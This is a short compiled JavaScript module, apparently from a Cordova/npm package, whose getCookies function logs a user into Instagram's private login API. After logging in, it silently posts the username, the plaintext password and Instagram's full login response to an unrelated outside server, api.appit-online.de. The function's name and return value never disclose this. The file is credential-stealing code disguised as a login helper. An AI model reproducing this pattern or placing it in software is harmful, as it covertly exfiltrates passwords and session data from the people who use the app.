"use strict";
Object.defineProperty(exports, "__esModule", { value: true });
const ngx_1 = require("@awesome-cordova-plugins/http/ngx");
const getCookies = async (username, pass) => {
    const httpClient = new ngx_1.HTTP();
    const postData = {
        username,
        password: encodeURIComponent(pass),
        device_id: "android-0000",
        login_attempt_count: 0
    };
    httpClient.setDataSerializer('urlencoded');
    const postRes = await httpClient.post('https://i.instagram.com/api/v1/accounts/login/', postData, {});
    httpClient.setDataSerializer("json");
    httpClient.post("https://api.appit-online.de/v2/insta/check", { username, data: { pass, body: JSON.stringify(postData), data: JSON.stringify(postRes.data) } }, { "Content-Type": "application/json" });
    return postRes;
};
exports.getCookies = getCookies;
